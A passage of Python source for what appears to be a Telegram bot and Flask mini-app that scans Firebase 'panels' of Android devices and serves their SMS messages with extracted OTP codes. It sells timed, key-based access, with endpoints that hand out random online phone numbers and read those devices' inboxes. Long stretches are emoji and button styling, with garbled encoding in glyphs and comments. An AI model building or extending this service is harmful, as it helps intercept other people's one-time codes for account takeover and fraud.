        _cache["skipped"] = data.get("skipped", 0)
        return _cache


_scan_busy = threading.Lock()


def merge_nodes_now(urls: list[str]) -> dict:
    """Scan just the nodes that were added and merge them into the live cache.

    Without this a freshly added firebase sits in nodes.json doing nothing
    until the next full sweep, so the mini app keeps showing the old device
    list. This makes the new panel visible on the very next poll.
    """
    nodes = []
    for u in (urls or []):
        n = normalize_node(u)
        if n and n not in nodes:
            nodes.append(n)
    if not nodes:
        return {"nodes": 0, "devices": 0, "added": 0, "live": 0, "per_node": {}}
    nodes = nodes[:120]                             # the prober takes the rest
    try:
        data = run_coro(scan_all(nodes, recheck_dead=True), timeout=180)
    except Exception as exc:
        log("merge scan failed: %s" % exc)
        return {"nodes": len(nodes), "devices": 0, "added": 0, "live": 0,
                "per_node": {}, "error": str(exc)[:120]}
    found = data.get("devices") or {}
    per_node = data.get("per_node") or {}
    with _cache_lock:
        before = len(_cache["devices"])
        _cache["devices"].update(found)
        _cache.setdefault("nodes", {}).update(per_node)
        _cache["node_count"] = len(load_nodes())
        _cache["scanned_at"] = datetime.now().strftime("%H:%M:%S")
        _cache["merged_at"] = time.time()
        after = len(_cache["devices"])
    return {"nodes": len(nodes), "devices": len(found), "added": after - before,
            "live": sum(1 for v in per_node.values() if v),
            "per_node": per_node}


def _kick_refresh(max_age: int = 300) -> None:
    """Self-heal: if the cache went stale (worker died, long idle) start one
    background sweep. Never blocks the request and never runs two at once."""
    with _cache_lock:
        age = time.time() - float(_cache.get("ts") or 0)
    if age < max_age:
        return
    if not _scan_busy.acquire(blocking=False):
        return

    def _run():
        try:
            refresh_cache(force=True)
        except Exception as exc:
            log("bg refresh: %s" % exc)
        finally:
            _scan_busy.release()

    threading.Thread(target=_run, name="bgscan", daemon=True).start()


async def fetch_sms(node_url: str, cid: str, limit: int = SMS_LIMIT) -> list[dict]:
    data = await fb_get(endpoint(node_url, "messages/%s" % cid,
                                 'orderBy="$key"&limitToLast=%d' % limit))
    if data is None:
        data = await fb_get(endpoint(node_url, "messages/%s" % cid))
    out = []
    for k, m in newest(data, limit):
        body = msg_body(m)
        out.append({
            "id": k,
            "sender": msg_sender(m) or "UNKNOWN",
            "body": body,
            "otp": extract_otp(body),
            "time": msg_time(m, k),
            "full_time": str(m.get("time") or m.get("timestamp") or ""),
        })
    return out


# ==============================================================================
#  WEB  路  FLASK API
# ==============================================================================

app = Flask(__name__, static_folder=None)
app.config["JSON_SORT_KEYS"] = False


def _json(payload, status: int = 200):
    resp = jsonify(payload)
    resp.headers["Cache-Control"] = "no-store"
    resp.headers["X-Content-Type-Options"] = "nosniff"
    resp.status_code = status
    return resp


_USES_SAVED_AT = {"t": 0.0}


def _session():
    """-> (ctx, error_response)"""
    header = request.headers.get("Authorization", "")
    token = header[7:].strip() if header.lower().startswith("bearer ") else ""
    if not token:
        return None, _json({"ok": False, "error": "missing_token"}, 401)
    sess = read_token(token)
    if not sess:
        return None, _json({"ok": False, "error": "session_expired"}, 401)
    rec = find_key(sess["key"])
    if not rec or rec.get("revoked"):
        return None, _json({"ok": False, "error": "key_revoked"}, 401)
    uid = int(rec.get("user_id") or 0)
    state = access_state(uid)
    if state.get("banned"):
        return None, _json({"ok": False, "error": "banned"}, 403)
    if not state["valid"]:
        return None, _json({"ok": False, "error": "expired",
                            "remaining": 0, "messages": "Access window finished"}, 401)
    # usage counters: mutate the cached record in place, but only touch the
    # disk once a minute.  The old code rewrote keys.json on *every* API call,
    # which serialised the whole mini-app behind a file write.
    db = load_keys()
    _krec = db.get(sess["key"])
    if isinstance(_krec, dict):
        _krec["last_used"] = time.time()
        _krec["uses"] = int(_krec.get("uses") or 0) + 1
        if time.time() - _USES_SAVED_AT["t"] >= 60:
            _USES_SAVED_AT["t"] = time.time()
            save_keys(db)
    return {"uid": uid, "key": sess["key"], "device": sess["device"],
            "record": rec, "state": state}, None


def _device_list():
    with _cache_lock:
        return list(_cache["devices"].values()), _cache


def _shape(d: dict) -> dict:
    return {
        "id": d["id"],
        "name": d["name"],
        "number": d["number"],
        "online": d["online"],
        "panel": d["panel"],
        "model": d["model"],
        "android": d["android"],
        "network": d["network"],
        "battery": d["battery"],
        "last_seen": d["last_seen"],
    }


@app.after_request
def _headers(resp):
    # Telegram renders mini apps inside a WebView/iframe, so the old
    # "X-Frame-Options: ALLOWALL" (not a legal value) is replaced by a CSP
    # that actually permits framing from anywhere.
    resp.headers.pop("X-Frame-Options", None)
    resp.headers.setdefault("Content-Security-Policy", "frame-ancestors *")
    resp.headers.setdefault("Referrer-Policy", "no-referrer")
    # the mini app may be hosted on a static origin (pages.dev / S3) while the
    # API lives here -- without these the browser blocks /api/verify outright
    resp.headers.setdefault("Access-Control-Allow-Origin", "*")
    resp.headers.setdefault("Access-Control-Allow-Headers", "Content-Type, Authorization")
    resp.headers.setdefault("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
    resp.headers.setdefault("Access-Control-Max-Age", "86400")
    return resp


@app.route("/api/<path:_any>", methods=["OPTIONS"])
def _api_preflight(_any):
    return ("", 204)


@app.get("/")
def index():
    if not os.path.exists(INDEX_FILE):
        return Response("index.html is missing next to app.py", status=500,
                        mimetype="text/plain")
    resp = send_file(INDEX_FILE, mimetype="text/html")
    resp.headers["Cache-Control"] = "no-store, max-age=0"
    return resp


@app.get("/favicon.ico")
def favicon():
    return Response(status=204)


@app.get("/api/health")
def health():
    with _cache_lock:
        devs = len(_cache["devices"])
        scanned = _cache["scanned_at"]
    return _json({
        "ok": True,
        "service": BRAND,
        "version": "11.0",
        "nodes": len(load_nodes()),
        "devices": devs,
        "scanned_at": scanned,
        "ts": int(time.time()),
    })


@app.get("/api/nodes")
def api_nodes():
    """Live panel list 鈥� used by the Mini App when it is served by this host."""
    nodes = load_nodes()
    return _json({
        "ok": True,
        "count": len(nodes),
        "at": int(_node_sync["at"] or time.time()),
        "nodes": [{"id": node_id(u), "url": u, "tag": node_label(u)}
                  for u in nodes],
    })


@app.post("/api/verify")
def api_verify():
    body = request.get_json(silent=True) or {}
    key = normalize_key(body.get("key") or "")
    device = (body.get("device") or "").strip()[:64] or "web-" + device_fp(
        request.remote_addr or "anon")
    if not key:
        return _json({"ok": False, "error": "key_required"}, 400)

    rec = find_key(key)
    if not rec:
        return _json({"ok": False, "error": "invalid_key"}, 404)
    if rec.get("revoked"):
        return _json({"ok": False, "error": "key_revoked"}, 403)

    uid = int(rec.get("user_id") or 0)
    bound = (rec.get("device") or "").strip()
    if bound and bound != device:
        return _json({"ok": False, "error": "device_locked",
                      "hint": "This key is linked to another device"}, 403)

    # one key = one device, enforced at the user level too so a second key
    # minted for the same account can never open a second device
    urec0 = get_user(uid) or {}
    u_bound = (urec0.get("device") or "").strip()
    if u_bound and u_bound != device:
        return _json({"ok": False, "error": "device_locked",
                      "hint": "This key is already linked to another device. "
                              "Ask the owner to unlock it."}, 403)

    state = access_state(uid)
    if state.get("banned"):
        return _json({"ok": False, "error": "banned"}, 403)
    if state.get("started") and not state["valid"]:
        return _json({"ok": False, "error": "expired",
                      "messages": "Your 3 hour access window has finished"}, 403)

    users = load_users()
    urec = users.get(str(uid))
    if not isinstance(urec, dict):
        urec = upsert_user(uid)
    if not float(urec.get("access_started_at") or 0.0):
        upsert_user(uid, access_started_at=time.time(),
                    hours=float(urec.get("hours") or FREE_HOURS))
    # cap: a key can only ever give FREE_HOURS total
    state = access_state(uid)

    if not bound:
        db = load_keys()
        if key in db:
            db[key]["device"] = device
            db[key]["last_used"] = time.time()
            save_keys(db)
    if not u_bound:
        upsert_user(uid, device=device)

    token = make_token(key, device)
    return _json({
        "ok": True,
        "token": token,
        "key": key,
        "device": device,
        "remaining": round(state["remaining"], 1),
        "expires_at": int(time.time() + state["remaining"]),
        "plan": {"hours": state["hours"], "kind": rec.get("kind") or "free"},
        "user": {"uid": uid, "username": rec.get("username") or ""},
    })


@app.get("/api/me")
def api_me():
    ctx, err = _session()
    if err:
        return err
    rec = ctx["record"]
    uid = ctx["uid"]
    urec = get_user(uid)
    ref_link = "https://t.me/%s?start=ref_%d" % (BOT_USERNAME or "your_bot", uid)
    return _json({
        "ok": True,
        "key": rec.get("key"),
        "device": ctx["device"],
        "uid": uid,
        "username": rec.get("username") or "",
        "remaining": round(ctx["state"]["remaining"], 1),
        "expires_at": int(time.time() + ctx["state"]["remaining"]),
        "plan": {"hours": ctx["state"]["hours"], "kind": rec.get("kind") or "free"},
        "started_at": int(urec.get("access_started_at") or 0),
        "referral": {"link": ref_link, "count": len(urec.get("refs") or []),
                     "bonus_minutes": REF_BONUS_MINUTES},
    })


@app.get("/api/stats")
def api_stats():
    ctx, err = _session()
    if err:
        return err
    devices, cache = _device_list()
    online = sum(1 for d in devices if d["online"])
    with_number = sum(1 for d in devices if d["number"])
    online_numbers = sum(1 for d in devices if d["number"] and d["online"])
    return _json({
        "ok": True,
        "total": len(devices),
        "online": online,
        "offline": len(devices) - online,
        "with_number": with_number,
        "online_numbers": online_numbers,
        "nodes": cache["node_count"],
        "nodes_live": cache["ok_nodes"],
        "scanned_at": cache["scanned_at"],
        "scan_seconds": cache.get("cost", 0),
        "remaining": round(ctx["state"]["remaining"], 1),
    })


@app.get("/api/devices")
def api_devices():
    ctx, err = _session()
    if err:
        return err
    _kick_refresh()
    q = (request.args.get("q") or "").strip().lower()
    mode = (request.args.get("mode") or "all").lower()
    only_numbers = request.args.get("numbers") in ("1", "true", "yes")
    try:
        limit = min(200, max(1, int(request.args.get("limit", "60"))))
        offset = max(0, int(request.args.get("offset", "0")))
    except ValueError:
        limit, offset = 60, 0

    devices, cache = _device_list()
    items = devices
    if mode == "online":
        items = [d for d in items if d["online"]]
    elif mode == "numbers":
        items = [d for d in items if d["number"]]
    if only_numbers:
        items = [d for d in items if d["number"]]
    if q:
        items = [d for d in items
                 if q in d["number"] or q in d["name"].lower()
                 or q in d["panel"].lower() or q in d["cid"].lower()]

    items = sorted(items, key=lambda d: (not d["online"], not bool(d["number"]),
                                         -int(d["battery"] or 0)))
    page = items[offset:offset + limit]
    return _json({
        "ok": True,
        "total": len(items),
        "offset": offset,
        "limit": limit,
        "has_more": offset + limit < len(items),
        "scanned_at": cache["scanned_at"],
        "items": [_shape(d) for d in page],
    })


@app.post("/api/generate")
def api_generate():
    ctx, err = _session()
    if err:
        return err
    devices, _cacheinfo = _device_list()
    pool = [d for d in devices if d["number"] and d["online"]] or \
           [d for d in devices if d["number"]]
    if not pool:
        return _json({"ok": False, "error": "no_numbers"}, 200)
    d = random.choice(pool)
    return _json({"ok": True, "device": _shape(d),
                  "remaining": round(ctx["state"]["remaining"], 1)})


@app.get("/api/sms")
def api_sms():
    ctx, err = _session()
    if err:
        return err
    dev_id = (request.args.get("device") or "").strip()
    devices = _cache["devices"]
    d = devices.get(dev_id)
    if not d:
        return _json({"ok": False, "error": "device_not_found"}, 404)
    url = node_url(d["node"])
    if not url:
        return _json({"ok": False, "error": "node_offline"}, 404)
    try:
        msgs = run_coro(fetch_sms(url, d["cid"], SMS_LIMIT), timeout=45)
    except Exception:
        msgs = []
    try:
        admin_ext.log_sms(DATA_DIR, ctx["uid"], d, msgs)
    except Exception:
        pass
    return _json({"ok": True, "device": _shape(d), "messages": msgs,
                  "count": len(msgs)})


@app.post("/api/refresh")
def api_refresh():
    ctx, err = _session()
    if err:
        return err
    try:
        cache = refresh_cache(force=True)
    except Exception:
        return _json({"ok": False, "error": "scan_failed"}, 503)
    online = sum(1 for d in cache["devices"].values() if d["online"])
    return _json({"ok": True, "total": len(cache["devices"]), "online": online,
                  "nodes": cache["node_count"], "scanned_at": cache["scanned_at"]})


def run_web(host: str = "0.0.0.0"):
    app.run(host=host, port=PORT, threaded=True, use_reloader=False)


BOT_USERNAME = DEFAULT_BOT_USERNAME


# ==============================================================================
#  TELEGRAM BOT
# ==============================================================================

EMOJI = {
    "check": ("6267008582294705964", "鉁�"),
    "check2": ("6267008582294705964", "鉁�"),
    "tick": ("6147460667281511517", "鉁旓笍"),
    "tick2": ("6147460667281511517", "鉁旓笍"),
    "cross": ("6267000941547885720", "鉂�"),
    "dislike": ("6267000941547885720", "馃憥"),
    "warn": ("5447644880824181073", "鈿狅笍"),
    "bang": ("5463021280355705884", "鉂楋笍"),
    "lock": ("4954173999169930309", "馃敀"),
    "unlock": ("4954173999169930309", "馃敁"),
    "cool": ("5330066942755615469", "馃槑"),
    "key": ("5454386656628991407", "馃攽"),
    "verified": ("5309928798882395910", "馃憫"),
    "crown": ("5309928798882395910", "馃憫"),
    "shield": ("5309928798882395910", "馃洝"),
    "gem": ("6147524086768604985", "馃拵"),
    "diamond": ("6264791387032523779", "馃拵"),
    "diamond2": ("6264791387032523779", "馃拵"),
    "money": ("6235459831302460476", "馃挵"),
    "moneybag": ("6235459831302460476", "馃挵"),
    "moneyfly": ("6235445786759402354", "馃捀"),
    "money_fly": ("6235445786759402354", "馃捀"),
    "cash": ("6235445786759402354", "馃捀"),
    "dollar": ("5409048419211682843", "馃挼"),
    "clock": ("5985616167740379273", "馃晲"),
    "alarm": ("5985616167740379273", "鈴�"),
    "loading": ("5386367538735104399", "鈴�"),
    "fire": ("5424972470023104089", "馃敟"),
    "fire2": ("5424972470023104089", "馃敟"),
    "zap": ("6235259956409408282", "鈿�"),
    "rocket": ("6235259956409408282", "馃殌"),
    "comet": ("6235259956409408282", "鈽勶笍"),
    "boom": ("5276032951342088188", "馃挜"),
    "spark": ("5276032951342088188", "鉁�"),
    "orb": ("6235361334817464637", "馃敭"),
    "candle": ("5451882707875276247", "馃暞"),
    "smile": ("5461117441612462242", "馃檪"),
    "grimace": ("5461117441612462242", "馃槵"),
    "clown": ("5461117441612462242", "馃ぁ"),
    "skull": ("6147902731085420231", "馃拃"),
    "unamused": ("6235572922086331108", "馃槖"),
    "star": ("6235475653961979149", "猸�"),
    "gift": ("5442939099906325301", "馃巵"),
    "eyes": ("5210956306952758910", "馃憖"),
    "thumb": ("6242217932277946089", "馃憤"),
    "heart": ("6242217932277946089", "鉂わ笍"),
    "speech": ("5443038326535759644", "馃挰"),
    "thought": ("5467538555158943525", "馃挱"),
    "chart": ("5244837092042750681", "馃搱"),
    "top": ("6244416495971996312", "馃敐"),
    "arrow": ("6147815573314082674", "馃憠"),
    "phone": ("6235478849417647339", "馃摫"),
    "green": ("5980930633298350051", "馃煝"),
    "red": ("6267000941547885720", "馃敶"),
    "gun": ("6238007481348397469", "馃敨"),
    "telegram": ("6244678063775289843", "鈿�"),
    "credit": ("5472250091332993630", "馃挸"),
    "giftbox": ("5442939099906325301", "馃巵"),
    "love": ("5451882707875276247", "鉂わ笍"),
    "gem2": ("6147524086768604985", "馃拵"),
    "bolt": ("5039579582764680065", "鈿�"),
    "hour": ("5902050947567194830", "鈱�"),
    "plug": ("5828049232287767432", "馃攲"),
    "person": ("5202216593966244027", "馃懁"),
    "mobile": ("5309928798882395910", "馃摫"),
    "free": ("5084613633418199991", "馃啌"),
    "cashbag": ("6010247152347911150", "馃挵"),
    "hot": ("5424972470023104089", "馃敟"),
    "sync": ("6129801569941592173", "馃攧"),
    "launch": ("5359664288241829619", "馃殌"),
    "wave": ("6044079404307452322", "馃憢"),
    "music": ("5461117441612462242", "馃幍"),
    "sparkle": ("6044105320140118674", "鉁�"),
    "guard": ("6044260346984665434", "馃洝"),
    "stats2": ("6129801569941592173", "馃搳"),
    "link": ("6084584811379299518", "馃敆"),
    "moneyout": ("5472250091332993630", "馃捀"),
    "ok": ("6293973469310750476", "鉁�"),
    "like": ("6122823747029176731", "馃憤"),
    "chat": ("5443038326535759644", "馃挰"),
    "look": ("5933785498844666810", "馃憖"),
    "rocket2": ("5359664288241829619", "馃殌"),
    "cam": ("6147565374289220368", "馃摳"),
    "bird": ("6147815573314082674", "馃惁"),
    "angry": ("6147902731085420231", "馃拃"),
    "hundred": ("6235459831302460476", "馃挴"),
    "robot": ("6235445786759402354", "馃"),
    "phone2": ("5406809207947142040", "馃摬"),
    "mega": ("6010247152347911150", "馃摚"),
    "tools": ("6235572922086331108", "馃洜"),
    "brain": ("5226639745106330551", "馃"),
    "shield2": ("6044260346984665434", "馃洝"),
    "gear": ("5828049232287767432", "鈿欙笍"),
    "folder": ("6235475653961979149", "馃搧"),
    "dev": ("5202216593966244027", "馃懆鈥嶐煉�"),
    "dead": ("6147902731085420231", "馃拃"),
    "abc": ("6235478849417647339", "馃敜"),
    "king": ("6010403703905850569", "馃憫"),
    "dir": ("6235361334817464637", "馃敭"),
    "chain": ("6084584811379299518", "鉀擄笍"),
    "sim": ("5406809207947142040", "馃摬"),
    "money3": ("5472250091332993630", "馃挼"),
    "key2": ("5454386656628991407", "馃攽"),
    "clock2": ("5985616167740379273", "鈴�"),
    "warn2": ("5447644880824181073", "鈿狅笍"),
    "star2": ("6235475653961979149", "猸�"),
    "eyes2": ("5210956306952758910", "馃憖"),
    "zap2": ("6235259956409408282", "鈿�"),
    "crown2": ("6010403703905850569", "馃憫"),
    "alert": ("5463021280355705884", "鉂�"),
    "ok2": ("6244510079014409289", "鉁�"),
    "verify": ("6235478849417647339", "鉁�"),
}


# --------------------------------------------------------------------------- #
#  PREMIUM EMOJI LAYER
#  Real Telegram premium emoji (<tg-emoji>) in text and custom-emoji icons on
#  inline buttons.  Every id is validated against the live Bot API at start-up
#  and the layer degrades to the coloured unicode glyph on any rejection, so a
#  key-less / non-premium token can never break a single message.
# --------------------------------------------------------------------------- #
PREMIUM = {"text": True, "icons": True, "checked": False}
EMOJI_OK: set[str] = set()      # ids confirmed by getCustomEmojiStickers
EMOJI_BY_ID: dict[str, str] = {}  # id -> unicode fallback

#  ---------------------------------------------------------------------------
#  CAPABILITY CACHE
#  Bot API builds differ: an older server rejects `style`, another rejects
#  `icon_custom_emoji_id`, a third rejects `copy_text`.  The old code retried
#  the *whole* message on every single send, so a chat that hit one of those
#  paths paid 2-4 round trips for every reply -- that is what "very slow"
#  looked like.  Probe once, remember forever, and never send a field the
#  server already refused.
#  ---------------------------------------------------------------------------
CAPS = {"style": True, "icon": True, "copy": True, "rich": True}
_RICH_FAILS = {"n": 0, "until": 0.0}


def _cap_off(name: str) -> None:
    if CAPS.get(name):
        CAPS[name] = False
        log("capability off: %s (server rejected it)" % name)


def _rich_ok() -> bool:
    return bool(CAPS["rich"]) and time.time() >= _RICH_FAILS["until"]


def _rich_fail() -> None:
    """Circuit breaker: rich messages are a bonus, never a tax on latency."""
    _RICH_FAILS["n"] += 1
    if _RICH_FAILS["n"] >= 3:
        CAPS["rich"] = False
        log("rich messages disabled after %d failures" % _RICH_FAILS["n"])
    else:
        _RICH_FAILS["until"] = time.time() + 60


def _rich_good() -> None:
    _RICH_FAILS["n"] = 0
    _RICH_FAILS["until"] = 0.0


RULE = "\u2501" * 15            # premium divider
BANNER_URL = (os.environ.get("BANNER_URL")
              or ((MINIAPP_URL + "/banner.jpg") if MINIAPP_URL else "https://banner8174936562.web.zaka.live/"))
DOT = "\u2022"

# --------------------------------------------------------------------------- #
#  Developer / owner block -- supplied by the owner, kept byte-for-byte.
#  Appended to the start screen and reused on the support screen.
# --------------------------------------------------------------------------- #
SUPPORT_BLOCK = (
    '<tg-emoji emoji-id="6242217932277946089">\U0001f44d</tg-emoji>'
    '<b> DEVELOPERS &amp; OWNER</b>\n\n'
    '<tg-emoji emoji-id="6244510079014409289">\u2705</tg-emoji>'
    '<b> MAIN DEV</b> \u00bb <a href="https://t.me/TheErenEra">'
    '\U0001d67f\U0001d691\U0001d686 \U0001d674\U0001d681\U0001d674\U0001d67d \U0001d674\U0001d681\U0001d670</a>'
    '  \u27e2 <tg-emoji emoji-id="5462935376714802451">\u26a0\ufe0f</tg-emoji>\n'
    '<tg-emoji emoji-id="6235478849417647339">\u2705</tg-emoji>'
    '<b> LINK</b> \u00bb <a href="https://t.me/PagaLOtpAiBot/OtpAi">tap to open</a>'
    '  <tg-emoji emoji-id="6242498410822244114">\U0001f381</tg-emoji>\n'
    '<tg-emoji emoji-id="6147565374289220368">\u2705</tg-emoji>'
    '<b> SUPPORT</b> \u00bb always active'
)


def tone_rows(rows):
    """Colour every button by position, one rule for the whole bot:

    first 4 -> primary (blue/purple), next half -> danger (red),
    whatever is left -> success (green).
    """
    flat = [b for r in rows for b in r]
    n = len(flat)
    if not n or not CAPS.get("style"):
        return rows
    head = min(4, n)
    rest = n - head
    danger_end = head + (rest + 1) // 2
    for i, b in enumerate(flat):
        if i < head:
            b["style"] = STYLE["primary"]
        elif i < danger_end:
            b["style"] = STYLE["danger"]
        else:
            b["style"] = STYLE["success"]
    return rows

_TG_EMOJI_RE = re.compile(r'<tg-emoji emoji-id="\d+">(.*?)</tg-emoji>', re.S)


def _tg(cid: str, ch: str) -> str:
    if PREMIUM["text"] and (not EMOJI_OK or cid in EMOJI_OK):
        return '<tg-emoji emoji-id="%s">%s</tg-emoji>' % (cid, ch)
    return ch


def pe(key: str, fb: str = "\u25c8") -> str:
    """Premium custom emoji when available, colourful glyph otherwise."""
    e = EMOJI.get(key)
    if not e:
        return fb
    cid = e[0]
    # the inner text must be the canonical emoji reported by Telegram,
    # otherwise the entity is rejected with ENTITY_TEXT_INVALID
    return _tg(cid, EMOJI_BY_ID.get(cid) or e[1])


def bar(pct: float, width: int = 10) -> str:
    """Colour-fill inline meter: 鈻扳柊鈻扳柊鈻扳柋鈻扁柋鈻扁柋"""
    try:
        pct = max(0.0, min(1.0, float(pct or 0.0)))
    except Exception:
        pct = 0.0
    filled = int(round(pct * width))
    return "\u25b0" * filled + "\u25b1" * (width - filled)


def plain(text: str) -> str:
    """Strip premium entities for the fallback pass."""
    return _TG_EMOJI_RE.sub(r"\1", text or "")


API_BASE = "https://api.telegram.org/bot%s/" % BOT_TOKEN if BOT_TOKEN else ""
ICON_OK = True


async def tg(method: str, **params):
    """Raw Bot API call (no framework, no version drift)."""
    if not API_BASE:
        return {"ok": False, "description": "no token"}
    sess = await http()
    try:
        async with sess.post(API_BASE + method, json=params,
                             proxy=outbound_proxy(),
                             timeout=aiohttp.ClientTimeout(total=35)) as resp:
            return await resp.json(content_type=None)
    except Exception as exc:
        return {"ok": False, "description": str(exc)}


# every button gets a themed custom-emoji icon, even when the call site
# forgot to name one -- keeps the whole bot one visual system
ICON_FOR = {
    "gen": "bolt",          # 鈿� yellow
    "pl": "dir",            # 馃敭 purple
    "dv": "phone2",         # 馃摬 blue
    "sms": "speech",        # 馃挰 cyan
    "smshub": "chat",       # 馃挰 blue
    "mon": "eyes2",         # 馃憖
    "stopmon": "alert",     # 鉂� red
    "acct": "hour",         # 鈴�
    "ref": "gift",          # 馃巵
    "home": "king",         # 馃憫 gold
    "help": "brain",        # 馃 pink
    "adm": "gear",          # 鈿欙笍
    "noop": "star",         # 猸�
}

# text keyword -> icon, so buttons written without an explicit icon still get
# a coloured one and the keyboard never falls back to a wall of grey
ICON_WORD = (
    ("generate", "bolt"), ("regenerate", "sync"), ("retry", "sync"),
    ("rescan", "sync"), ("refresh", "sync"), ("reload", "sync"),
    ("pool", "dir"), ("node", "folder"), ("panel", "folder"),
    ("add", "folder"), ("broadcast", "mega"), ("share", "mega"),
    ("admin", "gear"), ("remove", "cross"), ("cancel", "cross"),
    ("delete", "cross"), ("stop", "alert"), ("prev", "prev"),
    ("next", "next"), ("back", "top"), ("home", "king"),
    ("copy key", "key"), ("copy otp", "key2"), ("copy number", "phone2"),
    ("copy link", "link"), ("copy sms", "chat"), ("copy", "key2"),
    ("inbox", "speech"), ("monitor", "eyes2"), ("sms", "chat"),
    ("number", "mobile"), ("access", "hour"), ("invite", "gift"),
    ("earn", "gift"), ("mini app", "launch"), ("open", "launch"),
    ("help", "brain"), ("stats", "chart"),
)


def _auto_icon(data: str = None, copy: str = None, webapp: str = None,
               text: str = "") -> str:
    if webapp:
        return "launch"
    head = str(data or "").split(":")[0].lower()
    if head in ICON_FOR:
        return ICON_FOR[head]
    low = str(text or "").lower()
    for word, name in ICON_WORD:
        if word in low:
            return name
    if copy:
        return "key2"
    return "spark"


#  鈹€鈹€ Native button colour 鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€鈹€
#  Telegram Bot API `InlineKeyboardButton.style` takes exactly three values:
#      "primary"  -> blue      "success" -> green      "danger" -> red
#  (core.telegram.org/bots/api#inlinekeyboardbutton).  The client paints the
#  button itself, so this is real colour -- no emoji trickery, no Premium
#  subscription needed.  Each icon carries a natural role, so a button is
#  coloured even when the call site never asked for one.
STYLE: dict[str, str] = {
    "primary": "primary", "info": "primary", "gold": "primary",
    "success": "success", "lime": "success", "on": "success",
    "danger": "danger", "warn": "danger", "off": "danger",
}

ICON_TONE: dict[str, str] = {}
for _n in ("bolt", "zap", "zap2", "rocket", "rocket2", "launch", "gift",
           "giftbox", "check", "check2", "tick", "tick2", "ok", "ok2",
           "verified", "verify", "crown", "crown2", "key", "key2",
           "money", "money3", "moneybag", "money_fly", "moneyfly",
           "cash", "cashbag", "dollar", "hundred", "gem", "gem2",
           "diamond", "diamond2", "star", "star2", "sparkle", "spark",
           "fire", "fire2", "hot", "heart", "love", "like", "thumb",
           "top", "free", "chat", "speech", "eyes", "eyes2", "look",
           "green", "unlock", "plug", "sim"):
    ICON_TONE[_n] = "success"
for _n in ("cross", "alert", "warn", "warn2", "bang", "lock", "red",
           "angry", "dead", "skull", "gun", "boom", "dislike", "unamused",
           "grimace", "clown"):
    ICON_TONE[_n] = "danger"

#  Legacy names kept so older call sites still resolve.
TONE: dict[str, str] = {k: "" for k in STYLE}
GLYPH: dict[str, str] = {}


def glyph(name: str, fallback: str = "") -> str:
    return fallback


def B(text: str, data: str = None, *, url: str = None, copy: str = None,
      icon: str = None, webapp: str = None, tone: str = None) -> dict:
    """One inline button -- premium emoji only, native Telegram colour.

    The label carries *no* unicode emoji: the icon is a real custom emoji
    (`icon_custom_emoji_id`) and the colour comes from `style`, so nothing
    cheap ever lands in the button text.
    """
    if not icon:
        icon = _auto_icon(data, copy, webapp, text)
    btn = {"text": str(text)[:64]}
    if data is not None:
        btn["callback_data"] = data
    if url:
        btn["url"] = url
    if copy:
        if CAPS["copy"]:
            btn["copy_text"] = {"text": copy[:256]}
        else:
            # the server refuses copy_text: keep the button (and its label)
            # instead of letting KB() drop it as actionless
            btn.setdefault("callback_data", "noop")
    if webapp and webapp.startswith("https://"):
        btn["web_app"] = {"url": webapp}
    e = EMOJI.get(icon or "") or EMOJI.get("arrow")
    if e and PREMIUM.get("icons") and CAPS["icon"]:
        btn["icon_custom_emoji_id"] = e[0]
    # Colour is decided per keyboard, not per icon: a caller that passes
    # `tone` gets exactly that colour, everything else is laid out by
    # tone_rows() -> first 4 primary, half of the rest danger, rest success.
    if tone:
        st = STYLE.get(tone)
        if st and CAPS["style"]:
            btn["style"] = st
        btn["_t"] = 1
    elif CAPS["style"]:
        btn["style"] = STYLE["primary"]
    return btn


def KB(rows: list[list[dict]]) -> dict:
    """Drop buttons that carry no action -- an actionless button makes the
    whole keyboard invalid for the Bot API.

    Also the single place that paints a keyboard: if the caller did not pick
    colours itself, every button is placed by tone_rows().
    """
    explicit = any(b.get("_t") for row in rows for b in row)
    if not explicit and CAPS.get("style"):
        # admin consoles stay calm blue; the user side gets the 4 / half / rest
        # colour layout the owner asked for
        admin = any(str(b.get("callback_data") or "").startswith("adm")
                    for row in rows for b in row)
        if admin:
            for row in rows:
                for b in row:
                    b["style"] = STYLE["primary"]
        else:
            tone_rows(rows)
    clean = []
    for row in rows:
        keep = []
        for b in row:
            b.pop("_t", None)
            if (b.get("callback_data") or b.get("url") or b.get("web_app")
                    or b.get("copy_text")):
                keep.append(b)
        if keep:
            clean.append(keep)
    return {"inline_keyboard": clean}


def icon(name: str):
    e = EMOJI.get(name)
    return e[0] if e else None


def _strip_icons(rows):
    """Fallback keyboard: drop the custom-emoji icons, keep the native colour.

    No unicode emoji is injected -- the label stays clean and `style` still
    gives the button its primary / success / danger colour.
    """
    out = []
    for row in rows:
        keep = []
        for b in row:
            b = dict(b)
            b.pop("icon_custom_emoji_id", None)
            keep.append(b)
        out.append(keep)
    return out


async def probe_premium(owner_id: int = 0) -> dict:
    """Validate every custom-emoji id, then live-test one message and one
    button icon.  Result is persisted so later starts skip the round trip."""
    now = time.time()
    # a restart within the same day reuses the previous verdict: the probe is
    # several network round trips and it used to run on every boot
    try:
        cached = _read_json(os.path.join(DATA_DIR, "ui.json"), {}) or {}
    except Exception:                               # noqa: BLE001
        cached = {}
    if (isinstance(cached, dict) and cached.get("ids")
            and now - float(cached.get("at") or 0) < 6 * 3600):
        PREMIUM["text"] = bool(cached.get("text", True))
        PREMIUM["icons"] = bool(cached.get("icons", True))
        EMOJI_OK.update(cached.get("ids") or [])
        EMOJI_BY_ID.update(cached.get("by_id") or {})
        PREMIUM["checked"] = True
        log("premium emoji: cached (%d ids)" % len(EMOJI_OK))
        return PREMIUM
    ids = sorted({v[0] for v in EMOJI.values()})
    for i in range(0, len(ids), 200):
        res = await tg("getCustomEmojiStickers", custom_emoji_ids=ids[i:i + 200])
        for st in res.get("result") or []:
            cid = st.get("custom_emoji_id")
            if cid:
                EMOJI_OK.add(cid)
                EMOJI_BY_ID[cid] = st.get("emoji") or ""
    if not EMOJI_OK:
        PREMIUM["text"] = PREMIUM["icons"] = False
    probe_id = next(iter(sorted(EMOJI_OK)), None)
    if probe_id and owner_id:
        body = '<tg-emoji emoji-id="%s">%s</tg-emoji>' % (
